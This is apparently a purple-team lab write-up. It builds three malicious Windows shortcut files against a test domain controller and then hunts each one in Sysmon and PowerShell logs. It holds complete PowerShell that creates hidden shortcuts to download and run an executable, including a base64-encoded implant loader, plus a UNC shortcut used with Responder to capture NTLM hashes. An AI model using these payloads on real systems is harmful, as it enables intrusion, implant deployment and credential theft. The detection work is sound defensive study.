# a man with no face - lnk initial access

three malicious lnk variants built on dc01 with wscript.shell. kali 10.2.10.114 is the attacker, dc01 is the victim. hunting after each with sysmon and powershell logs.

## lnk downloader

host the exe on kali:
`sudo python3 -m http.server 8889`

build the lnk on windows, target powershell, args pull the exe off kali:
```
$obj = New-Object -ComObject WScript.Shell
$link = $obj.CreateShortcut("C:\Users\localuser\Desktop\PowerShell.lnk")
$link.WindowStyle = 7
$link.TargetPath = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
$link.Arguments = "-ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command (New-Object System.Net.WebClient).DownloadFile('http://10.2.10.114:8889/msgbox.exe','C:\Windows\Temp\msgbox.exe');Start-Process 'C:\Windows\Temp\msgbox.exe'"
$link.Save()
```
double-click PowerShell.lnk > msgbox pops, exe in `C:\Windows\Temp`. note the manual url has a space and wrong case, fix both or you get a 404.

## hunting it

```
$ev = Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational';StartTime=$t0}
$ev | Where-Object { $_.Id -eq 1 -and $_.Message -match 'msgBox' } | Format-List TimeCreated,Message
$ev | Where-Object { $_.Id -eq 11 -and $_.Message -match 'msgBox' } | Format-List TimeCreated,Message
$ev | Where-Object { $_.Id -eq 3 -and $_.Message -match '10.2.10.114' } | Format-List TimeCreated,Message
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational';Id=4104;StartTime=$t0} | Where-Object { $_.Message -match 'DownloadFile' } | Format-List TimeCreated,Message
```
event 1 x2 (powershell from explorer, msgbox from powershell), event 11 write to temp, event 3 out to 8889, 4104 the full command. event 22 empty (raw ip, no dns), event 10 empty (config only logs sensitive targets).

## base64 obfuscation

regen the implant on a live mtls listener, host on 8889. encode the payload:
```
$payload = "(New-Object System.Net.WebClient).DownloadFile('http://10.2.10.114:8889/implant.exe','C:\Windows\Temp\implant.exe');Start-Process 'C:\Windows\Temp\implant.exe'"
$bytes = [System.Text.Encoding]::Unicode.GetBytes($payload)
$encoded = [Convert]::ToBase64String($bytes)
Write-Output $encoded
# Invoke-Expression $payload   <- comment out or it runs on generate
```
build the lnk with the blob:
```
$link.Arguments = "-ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -EncodedCommand <BASE64>"
```
double-click ObfuscatedPowerShell.lnk > implant downloads and calls back, sliver session lands.

## hunting it

```
$e2 = Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational';StartTime=$t2}
$e2 | Where-Object { $_.Id -eq 1 -and $_.Message -match 'EncodedCommand' } | Format-List TimeCreated,Message
$e2 | Where-Object { $_.Id -eq 1 -and $_.Message -match 'implant' } | Format-List TimeCreated,Message
$e2 | Where-Object { $_.Id -eq 3 -and $_.Message -match '10.2.10.114' } | Format-List TimeCreated,Message
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational';Id=4104;StartTime=$t2} | Where-Object { $_.Message -match 'DownloadFile' } | Format-List TimeCreated,Message
```
event 1 shows the `-EncodedCommand` blob with implant.exe as the child. event 3 shows two hops, download on 8889 and the beacon back on 8888 (tagged T1036 masquerading, running from temp). 4104 is the one that matters, it logs the decoded DownloadFile in cleartext. sysmon only ever saw the blob.

## ntlm grabber

start responder on kali:
`sudo responder -I eth0`

build the lnk with a unc target on kali:
```
$obj = New-Object -ComObject WScript.Shell
$link = $obj.CreateShortcut("C:\Users\localuser\Desktop\ntlm.lnk")
$link.TargetPath = "\\10.2.10.114\NTLM.docx"
$link.WindowStyle = "1"
$link.IconLocation = "C:\Windows\SysWOW64\OneDrive.ico"
$link.Description = "NTLM Lnk File"
$link.Save()
```
double-click ntlm.lnk > windows auths as localuser, responder grabs the net-ntlmv2 hash. file open fails after, auth already left. http on 80 wont bind (apache has it), coercion is smb on 445. got a cred prompt on windows too, thats the fallback after the silent auth, hash was already gone.

## hunting it

```
$e3 = Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational';StartTime=(Get-Date).AddMinutes(-40)}
$e3 | Where-Object { $_.Id -eq 3 -and $_.Message -match 'DestinationPort: 445' } | Format-List TimeCreated,Message
$e3 | Where-Object { $_.Id -eq 3 -and $_.Message -match 'Image: System' } | Measure-Object
$e3 | Where-Object { $_.Id -eq 11 -and $_.Message -match 'ntlm.lnk' } | Format-List TimeCreated,Message
```
event 3 to 445 came back empty. system connects log fine (6) and kali traffic is there (the implant 8888/8889), but nothing on 445. config filters 445 as domain noise so the auth never logged. only sysmon proof is event 11 for ntlm.lnk getting created. hash itself only showed on responder.



Done!!!